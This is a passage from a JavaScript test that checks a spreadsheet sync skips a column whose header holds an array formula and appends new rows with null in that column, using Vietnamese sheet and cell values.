  assert.equal(pushRes.status, 200);

  // Column C (Phân loại lao động) has array formula in header -> skipped in batchUpdate for FM-1
  assert.equal(sheet.updates.some((u) => u.range.includes('!C')), false);
  assert.ok(sheet.updates.some((u) => u.range === "'Trang tính1'!B2" && u.values[0][0] === 'cập nhật 1'));

  // Appended row FM-2 puts null (never overwriting ARRAYFORMULA expansion) in column C
  assert.equal(sheet.appends.length, 1);
  assert.equal(sheet.appends[0][0], 'FM-2');
  assert.equal(sheet.appends[0][1], 'mới 2');
  assert.equal(sheet.appends[0][2], null);
});
